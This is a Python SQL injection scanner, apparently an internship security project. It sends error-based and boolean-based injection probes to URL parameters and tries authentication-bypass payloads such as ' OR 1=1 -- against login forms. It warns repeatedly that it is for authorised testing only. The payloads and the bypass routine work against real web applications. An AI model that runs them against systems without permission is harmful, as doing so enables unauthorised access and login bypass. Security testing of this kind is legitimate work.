#!/usr/bin/env python3
"""SQL Injection Scanner — Syntecxhub Cybersecurity Internship, Week 3 Project 1.

Probes URL parameters (and optionally a login form) of a target YOU are
authorised to test, using crafted inputs, and reports vulnerability
indicators: database error messages, boolean-based response differences
(TRUE vs FALSE condition), and authentication-bypass success.

LEGAL / ETHICAL USE ONLY: run this only against systems you own or have
explicit written permission to test — e.g. DVWA, a local test app, or a
lab. Scanning systems without permission may be illegal.

Stdlib only (urllib + concurrent.futures). No pip install needed.
"""
import argparse
import json
import logging
import re
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor, as_completed

USER_AGENT = "Syntecxhub-SQLi-Scanner/1.0 (educational; authorised testing only)"

ERROR_PATTERNS = [
    r"sqlite3\.(OperationalError|DatabaseError)",
    r"SQL syntax.*MySQL", r"mysql_fetch", r"ORA-\d{5}",
    r"PostgreSQL.*ERROR", r"pg_query\(\)",
    r"Microsoft.*ODBC.*SQL Server", r"Unclosed quotation mark",
    r"syntax error.*near", r"unterminated quoted string",
]

# (name, payload appended to the original parameter value)
ERROR_PAYLOAD = "'"
BOOLEAN_TRUE = " AND 1=1"
BOOLEAN_FALSE = " AND 1=2"
AUTH_BYPASS_PAYLOADS = ["' OR 1=1 --", "' OR '1'='1' --", "admin' --"]


class RateLimiter:
    """Simple shared delay between requests (rate-limiting)."""

    def __init__(self, delay):
        self.delay = delay
        self.lock = threading.Lock()
        self.last = 0.0

    def wait(self):
        with self.lock:
            now = time.monotonic()
            gap = self.last + self.delay - now
            if gap > 0:
                time.sleep(gap)
            self.last = time.monotonic()


class Scanner:
    def __init__(self, timeout=5.0, delay=0.2, logger=None):
        self.timeout = timeout
        self.limiter = RateLimiter(delay)
        self.log = logger or logging.getLogger("sqli-scanner")

    def fetch(self, url, data=None):
        self.limiter.wait()
        req = urllib.request.Request(url, data=data,
                                     headers={"User-Agent": USER_AGENT})
        start = time.monotonic()
        try:
            with urllib.request.urlopen(req, timeout=self.timeout) as resp:
                body = resp.read().decode("utf-8", "replace")
                return resp.status, body, time.monotonic() - start
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace"), time.monotonic() - start
        except Exception as e:  # connection errors, timeouts
            self.log.warning("request failed %s: %s", url, e)
            return None, "", time.monotonic() - start

    @staticmethod
    def with_param(url, param, value):
        parts = urllib.parse.urlsplit(url)
        query = dict(urllib.parse.parse_qsl(parts.query))
        query[param] = value
        return urllib.parse.urlunsplit(
            parts._replace(query=urllib.parse.urlencode(query)))

    def probe_param(self, url, param, original):
        """Run error-based and boolean-based probes on one parameter."""
        findings = []
        base_status, base_body, _ = self.fetch(url)
        self.log.info("baseline %s?%s=%s -> HTTP %s (%d bytes)",
                      url.split("?")[0], param, original, base_status, len(base_body))

        # 1) Error-based: a lone quote breaks concatenated SQL.
        test_url = self.with_param(url, param, original + ERROR_PAYLOAD)
        status, body, _ = self.fetch(test_url)
        for pattern in ERROR_PATTERNS:
            if re.search(pattern, body, re.I):
                findings.append({
                    "type": "error-based", "parameter": param,
                    "payload": original + ERROR_PAYLOAD, "url": test_url,
                    "evidence": f"database error matched /{pattern}/ (HTTP {status})",
                })
                self.log.warning("[VULN] error-based SQLi in '%s'", param)
                break

        # 2) Boolean-based: TRUE condition returns baseline, FALSE differs.
        true_url = self.with_param(url, param, original + BOOLEAN_TRUE)
        false_url = self.with_param(url, param, original + BOOLEAN_FALSE)
        _, true_body, _ = self.fetch(true_url)
        _, false_body, _ = self.fetch(false_url)
        if true_body == base_body and false_body != base_body and len(false_body) < len(base_body):
            findings.append({
                "type": "boolean-based", "parameter": param,
                "payload": original + BOOLEAN_TRUE + "  vs  " + original + BOOLEAN_FALSE,
                "url": true_url,
                "evidence": (f"TRUE response identical to baseline ({len(base_body)} bytes); "
                             f"FALSE response differs ({len(false_body)} bytes)"),
            })
            self.log.warning("[VULN] boolean-based SQLi in '%s'", param)
        return findings

    def probe_login(self, url, user_field="username", pass_field="password",
                    success_marker="Welcome"):
        """Try classic auth-bypass payloads against a login form (POST)."""
        findings = []
        # Baseline: wrong credentials must fail.
        data = urllib.parse.urlencode(
            {user_field: "no-such-user", pass_field: "wrong"}).encode()
        _, base_body, _ = self.fetch(url, data=data)
        baseline_ok = success_marker in base_body
        for payload in AUTH_BYPASS_PAYLOADS:
            data = urllib.parse.urlencode(
                {user_field: payload, pass_field: "anything"}).encode()
            status, body, _ = self.fetch(url, data=data)
            self.log.info("login probe %r -> HTTP %s", payload, status)
            if success_marker in body and not baseline_ok:
                findings.append({
                    "type": "auth-bypass", "parameter": user_field,
                    "payload": payload, "url": url,
                    "evidence": f"login succeeded with payload (HTTP {status}); "
                                "wrong-credential baseline failed",
                })
                self.log.warning("[VULN] auth bypass with %r", payload)
                break
        return findings


def main(argv=None):
    ap = argparse.ArgumentParser(
        description="SQL injection scanner for authorised targets only "
                    "(DVWA / local apps / labs you have permission to test).")
    ap.add_argument("url", help="target URL with query parameters, "
                                "e.g. http://127.0.0.1:8771/item?id=1")
    ap.add_argument("--login-url", help="also probe this login form URL (POST)")
    ap.add_argument("--success-marker", default="Welcome",
                    help="text shown after successful login (default: Welcome)")
    ap.add_argument("--threads", type=int, default=4, help="concurrent probes (default 4)")
    ap.add_argument("--delay", type=float, default=0.2,
                    help="minimum seconds between requests (default 0.2)")
    ap.add_argument("--timeout", type=float, default=5.0)
    ap.add_argument("--report", help="write JSON report to this file")
    ap.add_argument("--log-file", help="also log to this file")
    ap.add_argument("-v", "--verbose", action="store_true")
    args = ap.parse_args(argv)

    logging.basicConfig(level=logging.DEBUG if args.verbose else logging.INFO,
                        format="%(asctime)s %(levelname)s %(message)s",
                        datefmt="%H:%M:%S")
    if args.log_file:
        logging.getLogger().addHandler(logging.FileHandler(args.log_file))
    log = logging.getLogger("sqli-scanner")
    log.warning("Authorised testing only — target: %s", args.url)

    params = dict(urllib.parse.parse_qsl(urllib.parse.urlsplit(args.url).query))
    if not params and not args.login_url:
        ap.error("URL has no query parameters to probe; add e.g. ?id=1 or use --login-url")

    scanner = Scanner(timeout=args.timeout, delay=args.delay, logger=log)
    findings = []
    with ThreadPoolExecutor(max_workers=max(1, args.threads)) as pool:
        futures = [pool.submit(scanner.probe_param, args.url, p, v)
                   for p, v in params.items()]
        for fut in as_completed(futures):
            findings.extend(fut.result())
    if args.login_url:
        findings.extend(scanner.probe_login(
            args.login_url, success_marker=args.success_marker))

    print("\n=== SQL Injection Scan Report ===")
    print(f"Target: {args.url}")
    if findings:
        for f in findings:
            print(f"[VULNERABLE] {f['type']} via parameter '{f['parameter']}'")
            print(f"  payload : {f['payload']}")
            print(f"  evidence: {f['evidence']}")
    else:
        print("No SQL injection indicators found.")
    print(f"Total findings: {len(findings)}")

    if args.report:
        with open(args.report, "w") as fh:
            json.dump({"target": args.url, "findings": findings}, fh, indent=2)
        print(f"Report written to {args.report}")
    return 1 if findings else 0


if __name__ == "__main__":
    sys.exit(main())
